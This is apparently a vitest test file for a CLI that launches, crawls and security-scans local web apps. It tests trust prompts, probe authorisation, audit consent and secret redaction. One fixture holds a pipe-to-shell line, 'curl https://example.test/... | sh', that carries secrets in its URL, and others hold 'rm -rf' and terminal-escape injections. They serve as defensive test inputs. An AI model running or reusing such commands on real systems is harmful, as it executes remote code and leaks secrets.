import {
  mkdirSync,
  mkdtempSync,
  realpathSync,
  rmSync,
  symlinkSync,
  unlinkSync,
  writeFileSync,
} from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { PassThrough } from 'node:stream';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import {
  AuditConsentStore,
  createDefaultStages,
  DbSettingsStore,
  type SastResult,
} from '@verdict/core';
import { RunEventSchema, type RunEvent, type TestSpec } from '@verdict/shared';
import {
  openDataDirDatabase,
  runCommand,
  type RunCommandOptions,
  type RunStages,
} from '@verdict/cli';
import { withProbeStages } from './fixtures/probe-stages.js';

type BrowserStage = RunStages['browser'];
type CrawledPage = Parameters<BrowserStage['buildSmokeSpecs']>[0][number];
type SpecResult = Awaited<ReturnType<BrowserStage['runSpec']>>;
type BrowserPool = Awaited<ReturnType<BrowserStage['createBrowserPool']>>;

const SECRET = 'cli-Seeded-Secret-4d1e8b20';
const PACKAGE_SECRET = 'cli-Package-Secret-93ab07c4';

function page(url: string): CrawledPage {
  return {
    index: 0,
    depth: 0,
    url,
    requestedUrl: url,
    status: 200,
    navigationError: null,
    title: null,
    consoleErrors: [],
    pageErrors: [{ t: 1, message: `TypeError: token ${SECRET} is invalid`, stack: null }],
    failedRequests: [],
    httpErrors: [],
    axe: {
      status: 'ok',
      scanSucceeded: true,
      violations: [],
      byImpact: { minor: 0, moderate: 0, serious: 0, critical: 0 },
    },
    vitals: { lcpMs: null, cls: null, ttfbMs: null },
    screenshotPath: null,
    blocked: [],
    durationMs: 1,
  };
}

function result(slug: string, status: SpecResult['status']): SpecResult {
  return {
    slug,
    status,
    cancelled: false,
    durationMs: 3,
    failedStepIndex: status === 'failed' ? 2 : null,
    errorMessage: status === 'failed' ? `page error: token ${SECRET} is invalid` : null,
    actionHistory: [],
    finalUrl: null,
    documentStatus: 200,
    pageErrors: [],
    consoleErrors: [],
    httpErrors: [],
    transportFailures: [],
    blocked: [],
    evidence: [],
  };
}

function smoke(pages: readonly CrawledPage[]): TestSpec[] {
  return pages.map((crawled) => {
    const path = new URL(crawled.url).pathname;
    return {
      slug: `smoke${path === '/' ? '-home' : path.replaceAll('/', '-')}`,
      title: `Smoke: ${path}`,
      category: 'smoke',
      priority: path === '/' ? 'p0' : 'p1',
      requiresAuth: false,
      origin: 'smoke',
      steps: [{ action: 'goto', path }],
    };
  });
}

function stages(options: { hang?: boolean } = {}): RunStages {
  const pool = {
    workers: 1,
    closed: false,
    close: () => Promise.resolve(),
  } as unknown as BrowserPool;
  return {
    discover: () =>
      Promise.resolve({
        projectName: 'demo',
        fingerprint: 'sha256:x',
        cacheHit: false,
        routes: ['/'],
        dynamicSecrets: [],
        launchPlan: {
          kind: 'single',
          services: [
            {
              name: 'web',
              cwd: '.',
              command: { pm: 'npm', verb: 'run', script: 'dev' },
              healthPath: '/',
              servesHtml: true,
            },
          ],
          entryService: 'web',
        },
      }),
    createApp: (input) => ({
      launch: () => {
        input.onStatus({ service: 'web', status: 'up', url: 'http://localhost:4100' });
        return Promise.resolve([
          {
            name: 'web',
            status: 'up',
            origin: 'http://localhost:4100',
            servesHtml: true,
            error: undefined,
            stderrTail: [],
          },
        ]);
      },
      teardown: () => Promise.resolve({ survivors: [], busyPorts: [], unverifiable: 0 }),
    }),
    checkReachable: () => Promise.resolve({ ok: true, status: 200 }),
    browser: {
      createBrowserPool: () => Promise.resolve(pool),
      async crawl(_pool, crawlOptions) {
        const pages = [
          page(crawlOptions.startUrl),
          page(new URL('/about', crawlOptions.startUrl).href),
        ];
        for (const crawled of pages) crawlOptions.onPage(crawled);
        if (options.hang === true) await new Promise<never>(() => undefined);
        return { pages, cancelled: false, skippedByLimit: 0, durationMs: 1 };
      },
      buildSmokeSpecs: smoke,
      runSpec: (_pool, spec) =>
        Promise.resolve(result(spec.slug, spec.slug === 'smoke-home' ? 'passed' : 'failed')),
    },
  };
}

/**
 * Stages whose launch behaves like the AppLauncher when something Verdict cannot identify holds
 * the expected port: it asks about a highlighted script, then about reusing the listener.
 */
function unidentifiedListenerStages(asked: string[]): RunStages {
  const base = stages();
  return {
    ...base,
    createApp: (input) => ({
      async launch() {
        const script = await input.confirm.confirm({
          kind: 'risky-script',
          cwd: root,
          script: 'predev',
          body: 'rm -rf .cache',
          markers: ['rm'],
        });
        asked.push(`risky-script:${String(script)}`);
        const reuse = await input.confirm.confirm({
          kind: 'reuse-listener',
          service: 'web',
          port: 5173,
          pid: 4242,
        });
        asked.push(`reuse-listener:${String(reuse)}`);
        const origin = 'http://localhost:5173';
        if (reuse) {
          input.onStatus({ service: 'web', status: 'reused', url: origin });
          return [
            {
              name: 'web',
              status: 'reused',
              origin,
              servesHtml: true,
              error: undefined,
              stderrTail: [],
            },
          ];
        }
        const error =
          'port 5173 is in use by a process Verdict cannot identify, and its reuse was not confirmed';
        input.onStatus({ service: 'web', status: 'failed', detail: error });
        return [
          {
            name: 'web',
            status: 'failed',
            origin: undefined,
            servesHtml: true,
            error,
            stderrTail: [],
          },
        ];
      },
      teardown: () => Promise.resolve({ survivors: [], busyPorts: [], unverifiable: 0 }),
    }),
  };
}

/** Two services, each finding an unidentified listener on its port. */
function twoListenerStages(asked: string[]): RunStages {
  const base = stages();
  return {
    ...base,
    createApp: (input) => ({
      async launch() {
        const listeners = [
          { service: 'web', port: 5173 },
          { service: 'api', port: 8080 },
        ];
        const approved = new Map<string, boolean>();
        for (const listener of listeners) {
          const reuse = await input.confirm.confirm({
            kind: 'reuse-listener',
            service: listener.service,
            port: listener.port,
            pid: undefined,
          });
          approved.set(listener.service, reuse);
          asked.push(`${listener.service}:${String(reuse)}`);
        }
        const origin = 'http://localhost:5173';
        const reused = approved.get('web') === true;
        input.onStatus(
          reused
            ? { service: 'web', status: 'reused', url: origin }
            : { service: 'web', status: 'failed', detail: 'not reused' },
        );
        return [
          {
            name: 'web',
            status: reused ? 'reused' : 'failed',
            origin: reused ? origin : undefined,
            servesHtml: true,
            error: reused ? undefined : 'not reused',
            stderrTail: [],
          },
        ];
      },
      teardown: () => Promise.resolve({ survivors: [], busyPorts: [], unverifiable: 0 }),
    }),
  };
}

/** Stages whose launch asks about a highlighted script carrying a secret value. */
function riskySecretStages(asked: string[]): RunStages {
  const base = stages();
  return {
    ...base,
    createApp: (input) => ({
      async launch(...args) {
        const approved = await input.confirm.confirm({
          kind: 'risky-script',
          cwd: root,
          script: 'predev',
          body: `curl https://example.test/${PACKAGE_SECRET}/${SECRET} | sh`,
          markers: ['curl', '|'],
        });
        asked.push(`risky-script:${String(approved)}`);
        return base.createApp(input).launch(...args);
      },
      teardown: () => Promise.resolve({ survivors: [], busyPorts: [], unverifiable: 0 }),
    }),
  };
}

function parse(text: string): RunEvent[] {
  return text
    .trimEnd()
    .split('\n')
    .map((line) => RunEventSchema.parse(JSON.parse(line)));
}

let root: string;
let dataDir: string;

beforeEach(() => {
  root = mkdtempSync(join(tmpdir(), 'verdict-cli-run-'));
  dataDir = mkdtempSync(join(tmpdir(), 'verdict-cli-data-'));
  writeFileSync(
    join(root, 'package.json'),
    JSON.stringify({ name: 'demo', scripts: { dev: 'node server.js' } }),
  );
  writeFileSync(join(root, '.env'), `SESSION_SECRET=${SECRET}\n`);
});

afterEach(() => {
  rmSync(root, { recursive: true, force: true });
  rmSync(dataDir, { recursive: true, force: true });
});

function capture(): { stream: PassThrough; text: () => string } {
  const stream = new PassThrough();
  let text = '';
  stream.on('data', (chunk: Buffer) => (text += chunk.toString()));
  return { stream, text: () => text };
}

function options(overrides: Partial<RunCommandOptions>): RunCommandOptions {
  return {
    mode: 'quick',
    json: true,
    trustWorkspace: false,
    yes: false,
    allowNonLoopback: false,
    dataDir,
    ...overrides,
  };
}

describe('verdict run: probe authorisation', () => {
  const origin = 'http://127.0.0.1:4100';

  async function attachWithProbes(overrides: Partial<RunCommandOptions>, answer: string) {
    const out = capture();
    const err = capture();
    const ask = vi.fn<(question: string) => Promise<string>>().mockResolvedValue(answer);
    const code = await runCommand(
      options({ attach: origin, mode: 'deep', noLlm: true, ...overrides }),
      {
        stdout: out.stream,
        stderr: err.stream,
        ask,
        engine: { stages: withProbeStages(stages()) },
      },
    );
    expect(code, err.text()).toBe(0);
    return { ask, stdout: out.text(), stderr: err.text() };
  }

  it.each([
    'http://localhost/private-flag-value?token=hidden',
    'http://user:private-flag-value@localhost:4100',
    'HTTP://PRIVATE-FLAG-VALUE.EXAMPLE:80/',
  ])('returns exit 2 for invalid or non-loopback probe origin %s', async (invalid) => {
    const out = capture();
    const err = capture();
    expect(
      await runCommand(options({ attach: origin, allowProbes: [origin, invalid] }), {
        stdout: out.stream,
        stderr: err.stream,
      }),
    ).toBe(2);
    expect(err.text()).toContain('--allow-probes takes a plain loopback http(s) origin');
    expect(err.text()).not.toContain(invalid);
    expect(err.text()).not.toContain('token=hidden');
    expect(err.text()).not.toContain('user:private-flag-value@');
    expect(out.text()).toBe('');
  });

  it('forwards canonical flag origins without prompting', async () => {
    const { ask, stdout, stderr } = await attachWithProbes(
      { allowProbes: ['https://LOCALHOST:443/', 'HTTP://127.0.0.1:4100/'] },
      '',
    );
    expect(ask).not.toHaveBeenCalled();
    expect(parse(stdout).at(-1)).toMatchObject({
      type: 'run_finished',
      summary: {
        scanner: {
          probes: {
            origins: [
              { origin, status: 'pre_authorised' },
              { origin: 'https://localhost', status: 'not_in_origin_set' },
            ],
          },
        },
      },
    });
    expect(stderr).not.toContain('security probes not run');
  });

  it('asks in a TTY despite --yes and prints the probe summary', async () => {
    const { ask, stdout, stderr } = await attachWithProbes(
      { json: false, yes: true, allowProbes: ['http://127.0.0.1:4200'] },
      'y',
    );
    expect(ask).toHaveBeenCalledTimes(1);
    const question = ask.mock.calls[0]?.[0];
    expect(question).toContain(`Allow active security probes against ${origin}`);
    expect(question).toContain('20 failed logins using a synthetic @example.invalid user');
    expect(question).toContain('[y/N]');
    expect(stdout.split('\n')).toContain('  probes: completed, 2/150 requests used, 0 finding(s)');
    expect(stderr).not.toContain('security probes not run');
  });

  it('defaults a blank TTY answer to no', async () => {
    const { ask, stdout } = await attachWithProbes({}, '');
    expect(ask).toHaveBeenCalledTimes(1);
    expect(parse(stdout).at(-1)).toMatchObject({
      summary: { scanner: { probes: { origins: [{ origin, status: 'declined' }] } } },
    });
  });

  it('declines without a TTY even with --yes and --reuse-unidentified', async () => {
    const reused = 'http://localhost:5173';
    const out = capture();
    const err = capture();
    const reuseAnswers: string[] = [];
    const code = await runCommand(
      options({
        path: root,
        mode: 'deep',
        trustWorkspace: true,
        yes: true,
        reuseUnidentified: ['port=5173'],
        noLlm: true,
      }),
      {
        stdout: out.stream,
        stderr: err.stream,
        engine: { stages: withProbeStages(unidentifiedListenerStages(reuseAnswers)) },
      },
    );
    expect(code, err.text()).toBe(0);
    expect(reuseAnswers).toContain('reuse-listener:true');
    expect(parse(out.text()).at(-1)).toMatchObject({
      summary: {
        scanner: {
          probes: {
            status: 'not_run',
            reason: 'not_authorised',
            origins: [{ origin: reused, status: 'declined' }],
          },
        },
      },
    });
    expect(err.text().split('\n')).toContain(
      `verdict: warning: security probes not run for ${reused} (not_authorised); run again with --allow-probes ${reused}`,
    );
  });
});

describe('verdict run: dependency audit', () => {
  const registry = 'https://audit.example.test:443';

  function storeConsent(registryOrigin: string): void {
    const db = openDataDirDatabase(dataDir);
    try {
      new AuditConsentStore(new DbSettingsStore(db)).grant({
        projectPath: realpathSync.native(root),
        registryOrigin,
        packageManager: 'npm',
      });
    } finally {
      db.close();
    }
  }

  async function auditRun(
    overrides: Partial<RunCommandOptions> = {},
    findingText = { path: 'src/example.js', title: 'Dynamic code evaluation' },
  ) {
    writeFileSync(join(root, 'package-lock.json'), '{}');
    // Only the recording spawn below can be called. The empty file is for PATH lookup.
    const executable = process.platform === 'win32' ? 'npm.exe' : 'npm';
    writeFileSync(join(dataDir, executable), '', { mode: 0o755 });
    const spawned: (readonly string[])[] = [];
    const out = capture();
    const err = capture();
    const ask = vi.fn(() => Promise.resolve('yes'));
    const code = await runCommand(
      options({ path: root, mode: 'standard', trustWorkspace: true, noLlm: true, ...overrides }),
      {
        stdout: out.stream,
        stderr: err.stream,
        ask,
        env: { PATH: dataDir, npm_config_registry: registry },
        createStages: (stageOptions): RunStages => {
          const { scanner } = createDefaultStages({
            ...stageOptions,
            scanner: {
              ...stageOptions.scanner,
              spawn(_file, args) {
                spawned.push(args);
                throw new Error('recorded audit command');
              },
            },
          });
          if (scanner === undefined) throw new Error('missing scanner stage');
          return {
            ...stages(),
            scanner: {
              ...scanner,
              sast: (): Promise<SastResult> =>
                Promise.resolve({
                  status: 'completed',
                  filesScanned: 3,
                  filesSkipped: 0,
                  aborted: false,
                  candidates: [
                    {
                      kind: 'sast',
                      ruleId: 'code.eval-non-literal',
                      target: findingText.path,
                      severity: 'high',
                      confidence: 0.9,
                      verification: 'deterministic',
                      title: findingText.title,
                      hypothesis: 'A string is evaluated as code.',
                      recommendation: 'Use a fixed set of operations.',
                      observations: [
                        {
                          text: 'Dynamic evaluation',
                          evidenceIds: [`source:${findingText.path}:1`],
                        },
                      ],
                      locations: [{ path: findingText.path, line: 1, column: 1 }],
                    },
                  ],
                }),
            },
          };
        },
      },
    );
    expect(code, err.text()).toBe(0);
    expect(ask).not.toHaveBeenCalled();
    return { out: out.text(), stderr: err.text(), spawned };
  }

  it('passes normalised session consent to the real audit stage and keeps the NDJSON summary', async () => {
    const { out, stderr, spawned } = await auditRun({
      allowAuditRegistry: ['https://other.example.test', 'https://AUDIT.example.test/'],
    });
    expect(spawned).toEqual([['audit', '--json']]);
    expect(stderr).not.toContain('dependency audit not run');
    expect(parse(out).at(-1)).toMatchObject({
      type: 'run_finished',
      summary: { scanner: { audit: { status: 'failed', registryOrigin: registry } } },
    });
  }, 10_000);

  it('honours stored desktop consent without a flag', async () => {
    storeConsent(registry);
    const { stderr, spawned } = await auditRun();
    expect(spawned).toEqual([['audit', '--json']]);
    expect(stderr).not.toContain('dependency audit not run');
  }, 10_000);

  it('prints the scanner summary and warns once on stderr when consent is missing', async () => {
    const { out, stderr, spawned } = await auditRun({ json: false });
    expect(spawned).toEqual([]);
    expect(out.split('\n')).toContain(
      '  scanner: completed, 3 file(s) scanned, findings (0 critical, 1 high, 0 medium, 0 low), audit not_run (no_consent)',
    );
    expect(stderr).toBe(
      `verdict: warning: dependency audit not run (no_consent); run again with --allow-audit-registry ${registry}\n`,
    );
  }, 10_000);

  it('shows terminal controls and injected newlines in finding text and paths as escapes', async () => {
    const { out } = await auditRun(
      { json: false },
      {
        path: 'src/demo\u001b[2K\nnext.js',
        title: 'Registry\u009b\u202e\t\n title',
      },
    );
    expect(out.split('\n')).toContain(
      '    - [high] Registry\\u009b\\u202e\\t\\n title (scanner; location src/demo\\u001b[2K\\nnext.js:1:1)',
    );
    expect(out).not.toContain('\u001b');
    expect(out).not.toContain('\u009b');
    expect(out).not.toContain('\u202e');
  }, 10_000);

  it('warns about a changed registry in NDJSON mode', async () => {
    storeConsent('https://other.example.test');
    const { out, stderr, spawned } = await auditRun();
    expect(spawned).toEqual([]);
    expect(stderr).toBe(
      `verdict: warning: dependency audit not run (registry_changed); run again with --allow-audit-registry ${registry}\n`,
    );
    expect(parse(out).at(-1)).toMatchObject({
      type: 'run_finished',
      summary: { scanner: { audit: { status: 'not_run', reason: 'registry_changed' } } },
    });
  }, 10_000);

  it('rejects an invalid origin as a usage error before creating the stages', async () => {
    const out = capture();
    const err = capture();
    const createStages = vi.fn(() => stages());
    const code = await runCommand(
      options({ path: root, allowAuditRegistry: ['https://audit.example.test/?token=hidden'] }),
      { stdout: out.stream, stderr: err.stream, createStages },
    );
    expect(code).toBe(2);
    expect(out.text()).toBe('');
    expect(err.text()).toContain('--allow-audit-registry takes a plain http(s) origin');
    expect(err.text()).not.toContain('token=hidden');
    expect(createStages).not.toHaveBeenCalled();
  });
});

describe('verdict run', () => {
  it('prints the RunEvent stream as NDJSON, ending with the summary, without secrets', async () => {
    const out = capture();
    const err = capture();
    const code = await runCommand(options({ path: root, trustWorkspace: true }), {
      stdout: out.stream,
      stderr: err.stream,
      engine: { stages: stages() },
    });
    expect(err.text()).toBe('');
    expect(code).toBe(0);
    const lines = out.text().trimEnd().split('\n');
    const events = lines.map((text) => RunEventSchema.parse(JSON.parse(text)));
    expect(events[0]).toMatchObject({ type: 'phase', phase: 'discovering', status: 'started' });
    expect(events.map((event) => event.type)).toEqual(
      expect.arrayContaining([
        'service_status',
        'page_discovered',
        'test_finished',
        'score_updated',
      ]),
    );
    const last = events.at(-1);
    expect(last?.type).toBe('run_finished');
    if (last?.type !== 'run_finished') throw new Error('no summary');
    expect(last.summary).toMatchObject({ status: 'completed', partial: false });
    expect(last.summary.tests).toMatchObject({ total: 2, passed: 1, failed: 1 });
    expect(last.summary.pages).toHaveLength(2);
    expect(last.summary.score).not.toBeNull();
    expect(out.text()).not.toContain(SECRET);
    expect(out.text()).toContain('[REDACTED');
  });

  it('refuses a managed run of an untrusted folder with exit code 2', async () => {
    const out = capture();
    const err = capture();
    const code = await runCommand(options({ path: root, yes: true }), {
      stdout: out.stream,
      stderr: err.stream,
      engine: { stages: stages() },
    });
    expect(code).toBe(2);
    expect(out.text()).toBe('');
    expect(err.text()).toMatch(/is not trusted.*--trust-workspace/);
  });

  it('asks in a TTY and trusts the folder only after a yes', async () => {
    const out = capture();
    const err = capture();
    const asked: string[] = [];
    const code = await runCommand(options({ path: root, json: false }), {
      stdout: out.stream,
      stderr: err.stream,
      ask: (question) => {
        asked.push(question);
        return Promise.resolve('y');
      },
      engine: { stages: stages() },
    });
    expect(code).toBe(0);
    expect(asked).toEqual(['Trust this folder? [y/N] ']);
    expect(err.text()).toMatch(/does not sandbox it/);
    expect(out.text()).toMatch(/Run completed in/);
  });

  it('attaches to the same untrusted folder', async () => {
    const out = capture();
    const code = await runCommand(options({ path: root, attach: 'http://localhost:4100/' }), {
      stdout: out.stream,
      stderr: capture().stream,
      engine: { stages: stages() },
    });
    expect(code).toBe(0);
    expect(out.text()).toContain('"starting_app","status":"skipped"');
  });

  it('refuses a non-loopback attach URL without the explicit setting', async () => {
    const err = capture();
    const code = await runCommand(options({ attach: 'http://192.0.2.7:8080/', yes: true }), {
      stdout: capture().stream,
      stderr: err.stream,
      engine: { stages: stages() },
    });
    expect(code).toBe(2);
    expect(err.text()).toMatch(/not a loopback address/);
    const allowed = await runCommand(
      options({ attach: 'http://192.0.2.7:8080/', yes: true, allowNonLoopback: true }),
      { stdout: capture().stream, stderr: capture().stream, engine: { stages: stages() } },
    );
    expect(allowed).toBe(0);
  });

  it('--yes approves highlighted scripts but never the reuse of an unidentified listener', async () => {
    const out = capture();
    const err = capture();
    const asked: string[] = [];
    const code = await runCommand(options({ path: root, trustWorkspace: true, yes: true }), {
      stdout: out.stream,
      stderr: err.stream,
      engine: { stages: unidentifiedListenerStages(asked) },
    });
    // The app never started: a run error (PHASES Phase 4 exit codes).
    expect(code).toBe(2);
    expect(asked).toEqual(['risky-script:true', 'reuse-listener:false']);
    const events = parse(out.text());
    expect(events).not.toContainEqual(expect.objectContaining({ status: 'reused' }));
    expect(events).toContainEqual(
      expect.objectContaining({
        type: 'service_status',
        service: 'web',
        status: 'failed',
        detail: expect.stringContaining('port 5173 is held by an unidentified process') as unknown,
      }),
    );
    expect(events.some((event) => event.type === 'page_discovered')).toBe(false);
    const last = events.at(-1);
    if (last?.type !== 'run_finished') throw new Error('no summary');
    expect(last.summary.partialReason).toBe('startup');
    expect(err.text()).toMatch(
      /port 5173 is held by an unidentified process.*--reuse-unidentified/,
    );
  });

  it('reuses an unidentified listener with --reuse-unidentified', async () => {
    const out = capture();
    const asked: string[] = [];
    const code = await runCommand(
      options({ path: root, trustWorkspace: true, reuseUnidentified: ['service=web'] }),
      {
        stdout: out.stream,
        stderr: capture().stream,
        engine: { stages: unidentifiedListenerStages(asked) },
      },
    );
    expect(code).toBe(0);
    // Without --yes and without a TTY the highlighted script is still declined.
    expect(asked).toEqual(['risky-script:false', 'reuse-listener:true']);
    const events = parse(out.text());
    expect(events).toContainEqual(
      expect.objectContaining({ type: 'service_status', service: 'web', status: 'reused' }),
    );
    expect(events.some((event) => event.type === 'page_discovered')).toBe(true);
  });

  it('asks about the reuse in a TTY even with --yes', async () => {
    const questions: string[] = [];
    const asked: string[] = [];
    const code = await runCommand(options({ path: root, trustWorkspace: true, yes: true }), {
      stdout: capture().stream,
      stderr: capture().stream,
      ask: (question) => {
        questions.push(question);
        return Promise.resolve('y');
      },
      engine: { stages: unidentifiedListenerStages(asked) },
    });
    expect(code).toBe(0);
    expect(asked).toEqual(['risky-script:true', 'reuse-listener:true']);
    expect(questions).toHaveLength(1);
    expect(questions[0]).toMatch(/Port 5173 .*Reuse/);
  });

  it('cancels on abort (Ctrl+C) with exit code 130', async () => {
    const out = capture();
    const controller = new AbortController();
    const running = runCommand(options({ attach: 'http://localhost:4100/' }), {
      stdout: out.stream,
      stderr: capture().stream,
      signal: controller.signal,
      engine: { stages: stages({ hang: true }) },
    });
    while (!out.text().includes('page_discovered')) {
      await new Promise((resolve) => setTimeout(resolve, 10));
    }
    const cancelledAt = Date.now();
    controller.abort();
    expect(await running).toBe(130);
    expect(Date.now() - cancelledAt).toBeLessThan(2_000);
    expect(out.text().trimEnd().split('\n').at(-1)).toContain('"status":"cancelled"');
  });

  it('returns only after a slow teardown has finished, cancelled or not', async () => {
    for (const cancel of [false, true]) {
      const marks: string[] = [];
      const base = stages({ hang: cancel });
      const slow: RunStages = {
        ...base,
        createApp: (input) => ({
          ...base.createApp(input),
          async teardown() {
            marks.push('teardown started');
            await new Promise((resolve) => setTimeout(resolve, 600));
            marks.push('teardown finished');
            return { survivors: [], busyPorts: [], unverifiable: 0 };
          },
        }),
      };
      const out = capture();
      const controller = new AbortController();
      const running = runCommand(options({ path: root, trustWorkspace: true }), {
        stdout: out.stream,
        stderr: capture().stream,
        signal: controller.signal,
        engine: { stages: slow },
      }).then((code) => {
        marks.push('returned');
        return code;
      });
      if (cancel) {
        while (!out.text().includes('page_discovered')) {
          await new Promise((resolve) => setTimeout(resolve, 10));
        }
        controller.abort();
      }
      expect(await running).toBe(cancel ? 130 : 0);
      expect(marks).toEqual(['teardown started', 'teardown finished', 'returned']);
    }
  });

  it('returns once the engine is done even when the final report could not be sent', async () => {
    // A page status outside the event schema: `page_discovered` and `run_finished` cannot be
    // sent, so the engine closes the run with its fallback report and no `run_finished` event.
    const base = stages();
    const broken: RunStages = {
      ...base,
      browser: {
        ...base.browser,
        crawl(_pool, crawlOptions) {
          const crawled = { ...page(crawlOptions.startUrl), status: 1_500 };
          crawlOptions.onPage(crawled);
          return Promise.resolve({
            pages: [crawled],
            cancelled: false,
            skippedByLimit: 0,
            durationMs: 1,
          });
        },
      },
    };
    const out = capture();
    const outcome = await Promise.race([
      runCommand(options({ path: root, trustWorkspace: true }), {
        stdout: out.stream,
        stderr: capture().stream,
        engine: { stages: broken },
      }),
      new Promise<'hung'>((resolve) =>
        setTimeout(() => {
          resolve('hung');
        }, 5_000),
      ),
    ]);
    expect(outcome).toBe(2);
    expect(out.text()).not.toContain('"run_finished"');
  }, 10_000);

  it('binds --reuse-unidentified to the named service or port only', async () => {
    const byService: string[] = [];
    const err = capture();
    expect(
      await runCommand(
        options({ path: root, trustWorkspace: true, reuseUnidentified: ['service=web'] }),
        {
          stdout: capture().stream,
          stderr: err.stream,
          engine: { stages: twoListenerStages(byService) },
        },
      ),
    ).toBe(0);
    expect(byService).toEqual(['web:true', 'api:false']);
    expect(err.text()).toMatch(/port 8080 .*--reuse-unidentified port=8080/);

    const byPort: string[] = [];
    await runCommand(
      options({ path: root, trustWorkspace: true, reuseUnidentified: ['port=8080'] }),
      {
        stdout: capture().stream,
        stderr: capture().stream,
        engine: { stages: twoListenerStages(byPort) },
      },
    );
    expect(byPort).toEqual(['web:false', 'api:true']);

    const both: string[] = [];
    await runCommand(
      options({
        path: root,
        trustWorkspace: true,
        reuseUnidentified: ['service=web', 'port=8080'],
      }),
      {
        stdout: capture().stream,
        stderr: capture().stream,
        engine: { stages: twoListenerStages(both) },
      },
    );
    expect(both).toEqual(['web:true', 'api:true']);
  });

  it('asks separately for each listener the flag does not name', async () => {
    const questions: string[] = [];
    const asked: string[] = [];
    await runCommand(
      options({ path: root, trustWorkspace: true, reuseUnidentified: ['service=web'] }),
      {
        stdout: capture().stream,
        stderr: capture().stream,
        ask: (question) => {
          questions.push(question);
          return Promise.resolve('n');
        },
        engine: { stages: twoListenerStages(asked) },
      },
    );
    expect(asked).toEqual(['web:true', 'api:false']);
    expect(questions).toHaveLength(1);
    expect(questions[0]).toMatch(/Port 8080 for service "api"/);
  });

  it('rejects a --reuse-unidentified value that names no service or port', async () => {
    const err = capture();
    const code = await runCommand(
      options({ path: root, trustWorkspace: true, reuseUnidentified: ['web'] }),
      { stdout: capture().stream, stderr: err.stream, engine: { stages: stages() } },
    );
    expect(code).toBe(2);
    expect(err.text()).toMatch(/--reuse-unidentified.*service=<name>.*port=<n>/);
  });

  it('redacts root and package secrets from the trust and risky-script prompts', async () => {
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'demo', workspaces: ['apps/*'], scripts: { dev: 'turbo dev' } }),
    );
    mkdirSync(join(root, 'apps', 'web'), { recursive: true });
    writeFileSync(
      join(root, 'apps', 'web', 'package.json'),
      JSON.stringify({ name: 'web', scripts: { dev: `vite --base /${PACKAGE_SECRET}/` } }),
    );
    writeFileSync(join(root, 'apps', 'web', '.env'), `API_KEY=${PACKAGE_SECRET}\n`);
    const err = capture();
    const questions: string[] = [];
    const asked: string[] = [];
    const code = await runCommand(options({ path: root, json: false }), {
      stdout: capture().stream,
      stderr: err.stream,
      ask: (question) => {
        questions.push(question);
        return Promise.resolve('y');
      },
      engine: { stages: riskySecretStages(asked) },
    });
    expect(code).toBe(0);
    expect(asked).toEqual(['risky-script:true']);
    expect(questions).toHaveLength(2);
    expect(questions[1]).toMatch(/curl/);
    const shown = `${err.text()}\n${questions.join('\n')}`;
    expect(shown).toContain('vite');
    expect(shown).not.toContain(PACKAGE_SECRET);
    expect(shown).not.toContain(SECRET);
  });

  it('grants and launches only the canonical folder the prompt showed', async () => {
    const shownRoot = mkdtempSync(join(tmpdir(), 'verdict-cli-shown-'));
    const otherRoot = mkdtempSync(join(tmpdir(), 'verdict-cli-other-'));
    const linkBase = mkdtempSync(join(tmpdir(), 'verdict-cli-link-'));
    const link = join(linkBase, 'project');
    const manifest = JSON.stringify({ name: 'demo', scripts: { dev: 'node server.js' } });
    writeFileSync(join(shownRoot, 'package.json'), manifest);
    writeFileSync(join(otherRoot, 'package.json'), manifest);
    symlinkSync(shownRoot, link, 'junction');
    try {
      const out = capture();
      const err = capture();
      const code = await runCommand(options({ path: link, json: false }), {
        stdout: out.stream,
        stderr: err.stream,
        ask: (question) => {
          if (question.startsWith('Trust this folder')) {
            // While the prompt is open, the path is redirected to another checkout.
            unlinkSync(link);
            symlinkSync(otherRoot, link, 'junction');
          }
          return Promise.resolve('y');
        },
        engine: { stages: stages() },
      });
      expect(err.text()).toContain(realpathSync.native(shownRoot));
      expect(code).toBe(2);
      expect(err.text()).toMatch(/changed while/);
      expect(out.text()).not.toMatch(/Run completed/);

      // Neither checkout holds a grant: the other one is still refused.
      const other = capture();
      expect(
        await runCommand(options({ path: otherRoot }), {
          stdout: capture().stream,
          stderr: other.stream,
          engine: { stages: stages() },
        }),
      ).toBe(2);
      expect(other.text()).toMatch(/is not trusted/);
    } finally {
      rmSync(linkBase, { recursive: true, force: true });
      rmSync(shownRoot, { recursive: true, force: true });
      rmSync(otherRoot, { recursive: true, force: true });
    }
  });
});

describe('verdict run: findings and regression counts', () => {
  it('reports findings with source, severity, title and location, plus kept/heal/flaky counts', async () => {
    const out = capture();
    const code = await runCommand(options({ path: root, trustWorkspace: true }), {
      stdout: out.stream,
      stderr: capture().stream,
      engine: { stages: stages() },
    });
    expect(code).toBe(0);
    const events = parse(out.text());
    const finished = events.at(-1);
    if (finished?.type !== 'run_finished') throw new Error('no run_finished event');
    const { summary } = finished;
    // The failing smoke test is analyzed after RUNNING; without a model it is reported from
    // its evidence alone, without a source location.
    expect(summary.findings).toHaveLength(1);
    expect(summary.findings?.[0]).toMatchObject({
      source: 'runner',
      location: 'unknown',
      target: 'http://localhost:4100/about',
    });
    expect(summary.findings?.[0]?.severity).toMatch(/^(critical|high|medium|low)$/);
    expect(summary.findings?.[0]?.title).not.toBe('');
    expect(summary.regression).toEqual({
      kept: 0,
      healsPending: 0,
      healsApplied: 0,
      locatorUpdates: 0,
      retired: 0,
      flaky: 0,
    });
    expect(events.some((event) => event.type === 'finding')).toBe(true);
    expect(out.text()).not.toContain(SECRET);

    // The second run schedules the spec that passed as a kept regression test.
    const second = capture();
    await runCommand(options({ path: root, json: false }), {
      stdout: second.stream,
      stderr: capture().stream,
      engine: { stages: stages() },
    });
    const text = second.text();
    expect(text).toMatch(/regression: 1 kept spec\(s\) run first, 0 flaky/);
    expect(text).toMatch(/1 finding\(s\):/);
    expect(text).toMatch(/- \[(critical|high|medium|low)\] .+ \(runner; location unknown\)/);
    expect(text).toMatch(/> analyzing/);
    expect(text).not.toContain(SECRET);
  });
});
